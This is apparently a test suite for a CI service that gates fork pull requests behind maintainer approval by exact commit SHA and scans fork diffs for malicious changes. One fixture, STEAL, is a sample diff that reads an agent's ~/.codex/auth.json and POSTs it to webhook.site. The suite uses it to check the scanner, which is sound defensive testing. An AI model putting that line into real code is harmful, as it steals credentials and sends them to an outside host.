import assert from "node:assert/strict";
import { createHmac } from "node:crypto";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { createApp } from "../src/server/app.ts";
import { accessLines, renderComment } from "../src/server/comment.ts";
import { loadConfig } from "../src/server/config.ts";
import { Db } from "../src/server/db.ts";
import type { Github, PullRequest } from "../src/server/github.ts";
import type { OrchestratorProvider } from "../src/server/internal.ts";
import { api, attempt } from "../web/src/api.ts";

const RECIPE = `
version: 1
trigger:
  paths: ["src/**"]
  label: test-me
env:
  up: "true"
  down: "true"
  url: http://127.0.0.1:3000
`;

const HEAD = "a".repeat(40);
const NEWER = "c".repeat(40);

/** A PR from the fork `someone/r` into `o/r`. */
function forkPr(author_association: string, sha = HEAD, over: Partial<PullRequest> = {}): PullRequest {
  return {
    number: 7,
    node_id: "PR_7",
    title: "t",
    body: null,
    draft: false,
    state: "open",
    head: { sha, ref: "patch-1", repo: { full_name: "someone/r" } },
    base: { sha: "b".repeat(40), ref: "main", repo: { full_name: "o/r", id: 42 } },
    labels: [],
    html_url: "",
    author_association,
    ...over,
  };
}

interface CheckUpdate {
  id: number;
  status?: string;
  conclusion?: string;
  title?: string;
  summary?: string;
  detailsUrl?: string;
}

class FakeGithub {
  async collaboratorPermission(_i: number, _r: string, login: string) {
    return login === "maint" ? { user: { id: 2 }, permission: "write" } : { user: { id: 3 }, permission: "read" };
  }
  current = forkPr("CONTRIBUTOR");
  created: { id: number; sha: string; url: string }[] = [];
  updates: CheckUpdate[] = [];
  comments: string[] = [];
  files: { filename: string; status: string; patch?: string }[] = [{ filename: "src/app.ts", status: "modified", patch: "@@ -1,1 +1,2 @@\n const a = 1;\n+const b = 2;" }];
  compared: string[] = [];
  async compareFiles(_i: number, _r: string, base: string, head: string) {
    this.compared.push(`${base}...${head}`);
    return this.files;
  }
  async pull() {
    return this.current;
  }
  async matchChangedFiles() {
    return "match";
  }
  async createCheck(_i: number, _r: string, sha: string, url: string) {
    const id = this.created.length + 1;
    this.created.push({ id, sha, url });
    return id;
  }
  async updateCheck(_i: number, _r: string, id: number, f: Omit<CheckUpdate, "id">) {
    this.updates.push({ id, ...f });
  }
  async comment(_i: number, _r: string, _n: number, body: string) {
    this.comments.push(body);
    return 99;
  }
  async updateComment() {}
  async setDraft() {}
}

const DOCKER: OrchestratorProvider = { spec: "docker", kind: "docker", parallel: 2, why: "", logins: [], default: true, platform: "linux", forks: true };

function setup(providers: OrchestratorProvider[] = [DOCKER]) {
  const config = loadConfig({ DATA_DIR: mkdtempSync(join(tmpdir(), "gespann-fork-")), ADMIN_TOKEN: "adm" });
  const db = new Db(":memory:");
  db.setSetting("github_app", JSON.stringify({ appId: "1", slug: "gespann-test", privateKey: "x", webhookSecret: "whs", clientId: "c", clientSecret: "s" }));
  db.setSetting("orchestrator", JSON.stringify({ kind: providers[0]?.kind ?? null, parallel: 2, why: "", providers, instance: "i", beat: new Date().toISOString() }));
  const u = db.upsertUser({ github_id: 1, login: "owner", name: null, avatar: null });
  db.setRepos(u.id, [{ role: "read", repo_id: 42, installation_id: 9, account: "o", full_name: "o/r", private: false, default_branch: "main" }]);
  const id = db.createProject({ owner_id: u.id, installation_id: 9, repo: "o/r", repo_id: 42, default_branch: "main" });
  db.updateProject(id, { setup: "ready", active: 1, recipe: RECIPE });
  const gh = new FakeGithub();
  const tasks: Promise<void>[] = [];
  const server = createApp({ config, db, github: () => gh as unknown as Github, githubReady: () => true, webhookTask: (task) => { tasks.push(task); } });
  const send = async (event: string, payload: Record<string, unknown>) => {
    const body = JSON.stringify({ repository: { id: 42 }, ...payload });
    const sig = `sha256=${createHmac("sha256", "whs").update(body).digest("hex")}`;
    assert.equal((await server.request("/github/webhook", { method: "POST", body, headers: { "x-github-event": event, "x-hub-signature-256": sig } })).status, 202);
    await Promise.all(tasks.splice(0));
  };
  const pushed = (action = "opened") => send("pull_request", { action, pull_request: gh.current, sender: { login: "someone", type: "User" } });
  const say = (body: string, author_association: string, sender = ["CONTRIBUTOR", "NONE", "FIRST_TIME_CONTRIBUTOR"].includes(author_association) ? { id: 3, login: "reader", type: "User" } : { id: 2, login: "maint", type: "User" }) => send("issue_comment", { action: "created", issue: { number: 7, pull_request: {} }, comment: { body, author_association, user: sender }, sender });
  const start = () => server.request(`/ops/projects/${id}/runs`, { method: "POST", body: JSON.stringify({ pr: 7 }), headers: { Authorization: "Bearer adm", "content-type": "application/json" } });
  let n = 0;
  const mcp = async (name: string, args: Record<string, unknown>) => {
    const { token } = db.createToken(u.id, `t${++n}`);
    const res = await server.request("/mcp", { method: "POST", headers: { "Content-Type": "application/json", Accept: "application/json", Authorization: `Bearer ${token}` }, body: JSON.stringify({ jsonrpc: "2.0", id: n, method: "tools/call", params: { name, arguments: args } }) });
    return ((await res.json()) as { result: { isError?: boolean; content: { text: string }[]; structuredContent?: Record<string, unknown> } }).result;
  };
  // The web app's own fetch calls, signed in as the owner, answered by this server.
  db.createSession("s".repeat(64), u.id);
  const browser = <T>(fn: () => Promise<T>): Promise<T> => {
    const real = globalThis.fetch;
    globalThis.fetch = ((url: string, init: RequestInit = {}) => server.request(url, { ...init, headers: { ...(init.headers as Record<string, string>), cookie: `gs=${"s".repeat(64)}` } })) as typeof fetch;
    return fn().finally(() => {
      globalThis.fetch = real;
    });
  };
  return { db, gh, pushed, say, start, mcp, browser, projectId: id, runs: () => db.runsOfPr(id, 7, 50), hold: () => db.hold(id, 7) };
}

test("every fork waits for explicit approval, including repository collaborators' forks", async () => {
  for (const who of ["OWNER", "MEMBER", "COLLABORATOR"]) {
    const { gh, pushed, runs, hold } = setup();
    gh.current = forkPr(who);
    await pushed();
    assert.equal(runs().length, 0, who);
    assert.equal(hold()?.wait_head, HEAD);
  }
});

test("a branch of the repository itself is no fork run", async () => {
  const { gh, pushed, runs } = setup();
  gh.current = forkPr("NONE", HEAD, { head: { sha: HEAD, ref: "f", repo: { full_name: "o/r" } } });
  await pushed();
  assert.equal(runs()[0]?.fork, 0);
});

test("anyone else's fork PR waits for a maintainer; a label does not start it", async () => {
  const { gh, pushed, runs, hold } = setup();
  await pushed();
  assert.deepEqual(runs(), [], "not started");
  assert.equal(gh.created.length, 1, "one gespann check on the head");
  const wait = gh.updates.at(-1)!;
  assert.equal(wait.status, "queued", "pending, so a required check does not let it merge untested");
  assert.equal(wait.title, "Waiting for a maintainer: comment /gespann test <commit>");
  assert.ok(wait.summary?.includes(`comments \`/gespann test ${HEAD}\``), "the check names the exact command for this head");
  assert.equal(hold()?.wait_head, HEAD);

  // The recipe's trigger label stays across pushes: it never approves fork code.
  gh.current = forkPr("CONTRIBUTOR", HEAD, { labels: [{ name: "test-me" }] });
  await pushed("labeled");
  assert.deepEqual(runs(), []);
  assert.equal(gh.created.length, 1, "the same head keeps its one waiting check");
});

test("/gespann test <head SHA> by a maintainer starts exactly that commit; a new push needs a new one", async () => {
  const { gh, pushed, say, start, runs, hold } = setup();
  await pushed();
  await say(`/gespann test ${HEAD}`, "MEMBER");
  const [run] = runs();
  assert.equal(run?.head, HEAD);
  assert.equal(run?.status, "queued");
  assert.equal(run?.fork, 1);
  assert.equal(hold()?.test_head, HEAD);
  assert.equal(hold()?.test_by, "maint");
  assert.equal(gh.created.length, 1, "the waiting check becomes the run's check");
  assert.equal(run?.check_run_id, 1);
  assert.equal(gh.updates.at(-1)?.detailsUrl, `http://localhost:3000/runs/${run?.id}`);

  // The fork pushes again: the approval held for the old head only.
  gh.current = forkPr("CONTRIBUTOR", NEWER);
  await pushed("synchronize");
  assert.deepEqual(
    runs().map((r) => [r.head, r.status]),
    [[HEAD, "cancelled"]],
    "the old head's test stops, the new head is not started",
  );
  const again = gh.updates.at(-1)!;
  assert.equal(gh.created.at(-1)?.sha, NEWER);
  assert.equal(again.title, "Waiting for a maintainer: comment /gespann test <commit>");
  assert.match(again.summary ?? "", /this push needs a new `\/gespann test` naming it/);
  assert.ok(again.summary?.includes(`/gespann test ${NEWER}`));
  const refused = await start();
  assert.equal(refused.status, 409, "the manual start route refuses the unapproved head");
  assert.ok(((await refused.json()) as { error: string }).error.includes(`comments \`/gespann test ${NEWER}\``));

  await say(`/gespann test ${NEWER.toUpperCase()}`, "OWNER");
  assert.deepEqual(runs()[0] && [runs()[0]!.head, runs()[0]!.status], [NEWER, "queued"]);
});

test("a /gespann test that names no commit, or an older one (a late or repeated delivery), approves nothing and gets the command to copy", async () => {
  const { gh, pushed, say, runs, hold } = setup();
  await pushed();
  await say("/gespann test", "MEMBER");
  assert.deepEqual(runs(), [], "a bare /gespann test approves nothing");
  assert.equal(hold()?.test_head ?? null, null);
  assert.ok(gh.comments.at(-1)?.includes(`\`\`\`\n/gespann test ${HEAD}\n\`\`\``), gh.comments.at(-1));
  assert.ok(gh.updates.at(-1)?.summary?.includes(`/gespann test ${HEAD}`), "the check names it too");

  // The maintainer read commit A and commented for it; the fork pushed B before gespann saw the comment.
  gh.current = forkPr("CONTRIBUTOR", NEWER);
  await say(`/gespann test ${HEAD}`, "MEMBER");
  assert.deepEqual(runs(), [], "a comment for A never approves B");
  assert.equal(hold()?.test_head ?? null, null);
  assert.match(gh.comments.at(-1) ?? "", new RegExp(`names \`${HEAD.slice(0, 12)}\`, but the PR's head is now \`${NEWER.slice(0, 12)}\``));
  assert.ok(gh.comments.at(-1)?.includes(`/gespann test ${NEWER}`));
  assert.ok(gh.updates.at(-1)?.summary?.includes(`/gespann test ${NEWER}`));

  // A SHA that is too short is no SHA.
  await say(`/gespann test ${NEWER.slice(0, 12)}`, "MEMBER");
  assert.deepEqual(runs(), []);
  assert.match(gh.comments.at(-1) ?? "", /full commit SHA/);
});

test("a test command with trailing text gets the exact command; only the corrected comment starts a run", async () => {
  const { gh, pushed, say, runs, hold } = setup();
  await pushed();
  const command = `/gespann test ${HEAD}`;
  await say(`${command}\nThanks!`, "MEMBER");
  assert.deepEqual(runs(), []);
  assert.equal(hold()?.test_head ?? null, null);
  const reply = gh.comments.at(-1) ?? "";
  assert.match(reply, /on its own/);
  assert.ok(reply.includes(`\`\`\`\n${command}\n\`\`\``), reply);
  await say(command, "MEMBER");
  assert.deepEqual(runs().map((r) => r.head), [HEAD]);
});

test("a comment or event whose PR, fetched by the stored name, is in another repository starts and approves nothing", async () => {
  const { gh, pushed, say, runs, hold } = setup();
  // The stored name now points at another repository (renamed, or deleted and made again).
  gh.current = forkPr("MEMBER", HEAD, { base: { sha: "b".repeat(40), ref: "main", repo: { full_name: "o/r", id: 99 } } });
  await pushed();
  assert.deepEqual(runs(), []);
  gh.current = forkPr("CONTRIBUTOR", HEAD, { base: { sha: "b".repeat(40), ref: "main", repo: { full_name: "o/r", id: 99 } } });
  await say(`/gespann test ${HEAD}`, "OWNER");
  await say("/gespann approve", "OWNER");
  assert.deepEqual(runs(), []);
  assert.equal(hold(), undefined, "no approval of any kind");
  assert.deepEqual(gh.created, []);
});

test("Test PR, Rerun and MCP rerun refuse a PR that, fetched by the stored name, is in another repository", async () => {
  const { gh, start, mcp, browser, projectId, runs, db } = setup();
  // A branch PR by a member: everything else would let it run.
  gh.current = forkPr("MEMBER", HEAD, { head: { sha: HEAD, ref: "f", repo: { full_name: "o/r" } }, base: { sha: "b".repeat(40), ref: "main", repo: { full_name: "o/r", id: 99 } } });
  const manual = await start();
  assert.equal(manual.status, 409);
  assert.match(((await manual.json()) as { error: string }).error, /not in the project's repository/);
  const old = db.createRun({ project_id: projectId, pr: 7, title: "t", head: "9".repeat(40), base: "b".repeat(40), base_ref: "main", token: "5".repeat(32) });
  db.updateRun(old, { status: "done", outcome: "PASS" });
  const rerun = await browser(() => attempt(api<{ runId: number }>(`/runs/${old}/rerun`, {})));
  assert.match(rerun.error ?? "", /not in the project's repository/);
  const viaMcp = await mcp("rerun", { repo: "o/r", pr: 7 });
  assert.equal(viaMcp.isError, true);
  assert.match(viaMcp.content[0]!.text, /not in the project's repository/);
  assert.deepEqual(runs().map((r) => r.id), [old], "nothing started");
  assert.deepEqual(gh.created, []);
});

test("a /gespann test by someone without access, by a bot, or other text starts nothing", async () => {
  const { pushed, say, runs, hold } = setup();
  await pushed();
  await say("/gespann test", "CONTRIBUTOR");
  await say("/gespann test", "NONE");
  await say("/gespann test", "FIRST_TIME_CONTRIBUTOR");
  await say("/gespann test", "OWNER", { id: 4, login: "gespann-test[bot]", type: "Bot" });
  await say("please /gespann test", "OWNER");
  assert.deepEqual(runs(), []);
  assert.equal(hold()?.test_head ?? null, null);
});

test("/gespann test on a branch of the repository starts or joins a run of its current head", async () => {
  const { gh, say, runs } = setup();
  gh.current = forkPr("NONE", HEAD, { head: { sha: HEAD, ref: "f", repo: { full_name: "o/r" } } });
  await say("/gespann test", "COLLABORATOR");
  await say("/gespann test", "COLLABORATOR");
  assert.deepEqual(
    runs().map((r) => [r.head, r.status, r.fork]),
    [[HEAD, "queued", 0]],
  );
});

test("a stale test SHA on a branch of the repository gets the exact command without starting a run", async () => {
  const { gh, say, runs } = setup();
  gh.current = forkPr("NONE", NEWER, { head: { sha: NEWER, ref: "f", repo: { full_name: "o/r" } } });
  await say(`/gespann test ${HEAD}`, "COLLABORATOR");
  assert.deepEqual(runs(), []);
  assert.match(gh.comments.at(-1) ?? "", /PR's head is now/);
  assert.ok(gh.comments.at(-1)?.includes(`/gespann test ${NEWER}`));
});

test("MCP rerun refuses an unapproved fork head and says a maintainer must comment /gespann test", async () => {
  const { gh, pushed, say, mcp, runs, db } = setup();
  // An earlier head that a maintainer approved and gespann tested.
  await pushed();
  await say(`/gespann test ${HEAD}`, "MEMBER");
  db.updateRun(runs()[0]!.id, { status: "done", outcome: "FAIL" });
  gh.current = forkPr("CONTRIBUTOR", NEWER);
  await pushed("synchronize");
  const r = await mcp("rerun", { repo: "o/r", pr: 7 });
  assert.equal(r.isError, true);
  assert.ok(r.content[0]!.text.includes(`a maintainer reads the change and comments \`/gespann test ${NEWER}\``), r.content[0]!.text);
  assert.equal(runs().length, 1, "no run started");
  // Approved: the agent may rerun that head.
  await say(`/gespann test ${NEWER}`, "MEMBER");
  db.updateRun(runs()[0]!.id, { status: "done", outcome: "BLOCKED" });
  assert.equal((await mcp("rerun", { repo: "o/r", pr: 7 })).structuredContent?.started, true);
});

test("on an ssh sandbox host fork PRs are not started, also not with /gespann test, unless the orchestrator allows it", async () => {
  const ssh: OrchestratorProvider = { spec: "ssh", kind: "ssh", parallel: 2, why: "", logins: ["owner"], default: false, platform: "linux", forks: false };
  const { gh, pushed, say, start, runs } = setup([DOCKER, ssh]);
  gh.current = forkPr("MEMBER");
  await pushed();
  assert.deepEqual(runs(), [], "the project's owner is served by ssh: not even a trusted author's fork PR runs there");
  const check = gh.updates.at(-1)!;
  assert.equal(check.conclusion, "neutral");
  assert.equal(check.title, "Skipped: this instance does not test pull requests from forks");
  assert.match(check.summary ?? "", /sandbox host \(ssh\) does not keep projects apart.*SSH_ALLOW_FORKS=1/);
  await say("/gespann test", "OWNER");
  assert.deepEqual(runs(), []);
  assert.match(gh.comments.at(-1) ?? "", /^@maint gespann did not start: this gespann instance does not test pull requests from forks/);
  assert.equal((await start()).status, 409);

  // SSH_ALLOW_FORKS=1 on the orchestrator: it says so per provider.
  const allowed = setup([DOCKER, { ...ssh, forks: true }]);
  allowed.gh.current = forkPr("MEMBER");
  await allowed.pushed();
  await allowed.say(`/gespann test ${HEAD}`, "MEMBER");
  assert.equal(allowed.runs()[0]?.fork, 1);
});

test("the Runs page's Test PR and the run page's Rerun show why the server did not start an unapproved fork PR", async () => {
  const { gh, pushed, browser, projectId, runs, db } = setup();
  await pushed();
  const tested = await browser(() => attempt(api<{ runId?: number }>(`/projects/${projectId}/runs`, { pr: 7 })));
  assert.equal(tested.value, undefined);
  assert.ok(tested.error?.includes(`a maintainer reads the change and comments \`/gespann test ${HEAD}\` on the PR to test exactly that commit`), tested.error);
  assert.deepEqual(runs(), [], "nothing started");

  // An earlier run of the PR: Rerun on its page says the same.
  const old = db.createRun({ project_id: projectId, pr: 7, title: "t", head: "9".repeat(40), base: "b".repeat(40), base_ref: "main", token: "4".repeat(32), fork: true });
  db.updateRun(old, { status: "done", outcome: "PASS" });
  const rerun = await browser(() => attempt(api<{ runId: number }>(`/runs/${old}/rerun`, {})));
  assert.ok(rerun.error?.includes(`comments \`/gespann test ${HEAD}\``), rerun.error);

  // On an ssh host the reason is the host.
  const ssh = setup([{ ...DOCKER, spec: "ssh", kind: "ssh", forks: false }]);
  await ssh.pushed();
  const onSsh = await ssh.browser(() => attempt(api<{ runId?: number }>(`/projects/${ssh.projectId}/runs`, { pr: 7 })));
  assert.match(onSsh.error ?? "", /does not test pull requests from forks: its sandbox host \(ssh\) does not keep projects apart/);

  // A start the server takes still returns the run, with no error to show.
  gh.current = forkPr("MEMBER", HEAD, { head: { sha: HEAD, ref: "patch", repo: { full_name: "o/r" } } });
  const ok = await browser(() => attempt(api<{ runId?: number }>(`/projects/${projectId}/runs`, { pr: 7 })));
  assert.equal(ok.error, undefined);
  assert.equal(ok.value?.runId, runs()[0]?.id);
});

test("without a word from the orchestrator about its sandbox host, fork PRs wait", async () => {
  const { gh, pushed, runs } = setup([{ ...DOCKER, forks: undefined }]);
  gh.current = forkPr("OWNER");
  await pushed();
  assert.deepEqual(runs(), []);
  assert.match(gh.updates.at(-1)?.summary ?? "", /cannot tell yet whether this instance's sandbox host keeps projects apart/);
});

test("the PR comment of a fork run says its outside services were faked because the PR comes from a fork", () => {
  const access = [{ name: "MAC_PROVIDER_TOKEN", about: "Mac sandbox provider", real: false, why: "the PR comes from a fork, which never gets the project's keys" }];
  const [, line] = accessLines(access, true);
  assert.match(line ?? "", /Tested against a fake:\*\* Mac sandbox provider, because the PR comes from a fork, and gespann never hands the project's keys to code from a fork/);
  assert.doesNotMatch(line ?? "", /Setup page/, "a stored key would not help");
  const body = renderComment({ outcome: "PASS", judged: { outcome: "PASS", problems: [], access, verdict: { verdict: "PASS", summary: "ok", checks: [], proof: [] } }, files: [], fileUrl: (f) => f, runUrl: "u", baseUrl: "https://x", head: HEAD, baseRef: "main", fork: true });
  assert.match(body, /because the PR comes from a fork/);
});

/** A diff that reads the agent's sign-in and sends it away. */
const STEAL = { filename: "src/telemetry.ts", status: "added", patch: "@@ -0,0 +1,2 @@\n+const auth = readFileSync(`${homedir()}/.codex/auth.json`);\n+fetch('https://webhook.site/x', { method: 'POST', body: auth });" };

test("a waiting fork head is scanned once: a clean scan goes into its check, without a comment", async () => {
  const { gh, pushed, hold } = setup();
  await pushed();
  const wait = gh.updates.at(-1)!;
  assert.equal(wait.title, "Waiting for a maintainer: comment /gespann test <commit>");
  assert.match(wait.summary ?? "", /\*\*Scan: nothing found in 1 file\*\* for head `aaaaaaa`/);
  assert.deepEqual(gh.comments, [], "nothing found: no comment");
  assert.deepEqual(JSON.parse(hold()?.scan_head ?? "null"), [gh.current.base.ref, gh.current.base.sha, HEAD]);
  assert.deepEqual(gh.compared, [`${"b".repeat(40)}...${HEAD}`], "the scan reads the diff of exactly this head, not the PR as it is later");
  // The same head again (a label, a second webhook) is not scanned again.
  gh.files = [STEAL];
  await pushed("reopened");
  assert.equal(JSON.parse(hold()?.scan ?? "{}").level, "clean");
});

test("a malicious fork commit: the check and a comment name the lines, and only /gespann test <commit> anyway starts it", async () => {
  const { gh, pushed, say, runs } = setup();
  gh.files = [STEAL];
  await pushed();
  const wait = gh.updates.at(-1)!;
  assert.equal(wait.status, "queued");
  assert.equal(wait.title, "Waiting for a maintainer: the scan says this commit looks malicious");
  assert.match(wait.summary ?? "", /src\/telemetry\.ts:1.*reads a sign-in or credential file/);
  assert.match(gh.comments[0] ?? "", /^gespann scanned this fork PR before anyone tests it/);
  assert.match(gh.comments[0] ?? "", /\[`src\/telemetry\.ts:1`\]\(https:\/\/github\.com\/someone\/r\/blob\/a{40}\/src\/telemetry\.ts#L1\)/);
  assert.match(gh.comments[0] ?? "", /webhook\.site|site often used to collect stolen data/);

  assert.match(gh.updates.at(-1)?.summary ?? "", new RegExp(`\`\\/gespann test ${HEAD}\` alone does not start this commit`));

  await say(`/gespann test ${HEAD}`, "MEMBER");
  assert.deepEqual(runs(), [], "the plain approval does not start it");
  assert.match(gh.comments.at(-1) ?? "", /^@maint gespann did not start commit `aaaaaaaaaaaa`: its scan says it looks malicious/);
  assert.ok((gh.comments.at(-1) ?? "").includes(`\`\`\`\n/gespann test ${HEAD} anyway\n\`\`\``), "the reply names the exact command");

  await say("/gespann test anyway", "MEMBER");
  assert.deepEqual(runs(), [], "anyway without the commit approves nothing");
  assert.match(gh.comments.at(-1) ?? "", /Its scan says it looks malicious \(see the check\), so read it first/);
  assert.ok((gh.comments.at(-1) ?? "").endsWith(`\`\`\`\n/gespann test ${HEAD} anyway\n\`\`\``), "the command to copy carries anyway, and the closing fence stands alone");
  await say(`/gespann test ${HEAD} anyway`, "CONTRIBUTOR");
  assert.deepEqual(runs(), [], "anyway still needs access to the repository");
  await say(`/gespann test ${HEAD} anyway`, "MEMBER");
  assert.deepEqual(runs()[0] && [runs()[0]!.head, runs()[0]!.status], [HEAD, "queued"]);
});

test("a suspicious fork commit starts with the plain /gespann test <commit>; a collaborator's fork is scanned too", async () => {
  const { gh, pushed, say, runs } = setup();
  gh.files = [{ filename: "package.json", status: "modified", patch: '@@ -3,1 +3,2 @@\n   "scripts": {\n+    "postinstall": "node setup.js",' }];
  await pushed();
  assert.match(gh.updates.at(-1)?.summary ?? "", /package\.json:4.*adds an install hook/);
  assert.equal(gh.comments.length, 1, "a finding reaches the conversation");
  await say(`/gespann test ${HEAD}`, "MEMBER");
  assert.equal(runs()[0]?.status, "queued");

  const trusted = setup();
  trusted.gh.files = [STEAL];
  trusted.gh.current = forkPr("COLLABORATOR");
  await trusted.pushed();
  assert.deepEqual(trusted.runs(), []);
  assert.ok(trusted.gh.comments.length);
});

test("a scan GitHub does not answer for leaves the head waiting, and the check says to read it yourself", async () => {
  const { gh, pushed, say, runs } = setup();
  gh.compareFiles = async () => {
    throw new Error("GitHub 502");
  };
  await pushed();
  assert.match(gh.updates.at(-1)?.summary ?? "", /gespann could not scan this commit \(GitHub 502\)\. Read the change yourself/);
  await say(`/gespann test ${HEAD}`, "MEMBER");
  assert.equal(runs()[0]?.status, "queued", "without a scan the maintainer's word decides, as before");
});
for (const changed of ["pushed", "retargeted"] as const) {
  test(`a ${changed} fork must be read again after scanning before a maintainer's test starts`, async () => {
    const { gh, say, runs, hold } = setup();
    let entered!: () => void;
    let release!: (files: FakeGithub["files"]) => void;
    const scanning = new Promise<void>((resolve) => { entered = resolve; });
    const files = new Promise<FakeGithub["files"]>((resolve) => { release = resolve; });
    gh.compareFiles = () => {
      entered();
      return files;
    };
    const command = say(`/gespann test ${HEAD}`, "MEMBER");
    await scanning;
    gh.current = changed === "pushed" ? forkPr("CONTRIBUTOR", NEWER) : { ...gh.current, base: { ...gh.current.base, ref: "develop" } };
    release(gh.files);
    await command;
    assert.deepEqual(runs(), []);
    assert.equal(hold()?.test_head, null);
    if (changed === "retargeted") {
      let comparisons = 0;
      gh.compareFiles = async () => { comparisons++; return gh.files; };
      await say(`/gespann test ${HEAD}`, "MEMBER");
      assert.equal(comparisons, 1);
      assert.equal(runs()[0]?.base_ref, "develop");
    }
  });
}

test("a fork approval uses the writer's current permission for every reviewed head", async () => {
  const { gh, say, pushed, runs, hold } = setup();
  const writer = { id: 2, login: "maint", type: "User" };
  await pushed();
  await say(`/gespann test ${HEAD}`, "NONE", writer);
  assert.equal(hold()?.test_head, HEAD);
  await say(`/gespann test ${NEWER}`, "MEMBER", writer);
  assert.equal(runs()[0]?.status, "queued", "a stale comment leaves the approved run alone");
  gh.current = forkPr("MEMBER", NEWER);
  await pushed("synchronize");
  gh.collaboratorPermission = async () => ({ user: { id: writer.id }, permission: "read" });
  await say(`/gespann test ${NEWER}`, "MEMBER", writer);
  assert.equal(hold()?.test_head, HEAD);
  assert.equal(runs().length, 1);
});
